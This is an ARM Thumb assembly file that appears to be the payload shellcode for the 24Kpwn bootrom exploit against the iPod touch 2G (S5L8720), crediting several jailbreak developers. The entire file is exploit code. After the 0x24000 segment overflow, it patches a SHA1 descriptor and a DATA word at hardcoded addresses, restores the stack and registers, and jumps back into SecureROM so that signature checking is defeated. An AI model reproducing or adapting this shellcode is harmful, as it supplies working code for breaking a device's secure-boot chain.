@ 24Kpwn shellcode for S5L8720 (iPod touch 2G) old bootrom, iBoot-240.x.
@ Restores the first DATA word and resumes after the image3 tag loop.
@ Credit: 24Kpwn (0x24000 segment overflow) by chronic, CPICH, ius,
@ MuscleNerd, Planetbeing, pod2g, posixninja, et al.

.text
.code 16
.thumb_func
.global _start
_start:
    ldr  r0, sha1_dword_value
    ldr  r1, sha1_dword_address
    str  r0, [r1]                    @ repair the SHA1 descriptor the overflow hit
    ldr  r0, data_word
    ldr  r1, data_address
    str  r0, [r1]                    @ restore the first DATA word
    ldr  r0, frame
    mov  sp, r0
    add  sp, #0x38
    movs r0, #0
    pop  {r2-r4}
    mov  r8, r2
    mov  r10, r3
    mov  r11, r4
    pop  {r4-r7}
    pop  {r1}
    movs r0, #0
    movs r5, #0
    ldr  r1, resume
    bx   r1                          @ back into SecureROM
.p2align 2, 0
frame:              .word 0x2202fed4
data_address:       .word 0x22000020
data_word:          .word 0          @ filled in by reimagine
sha1_dword_address: .word 0x220240fc
sha1_dword_value:   .word 0x38000040
resume:             .word 0x22cf
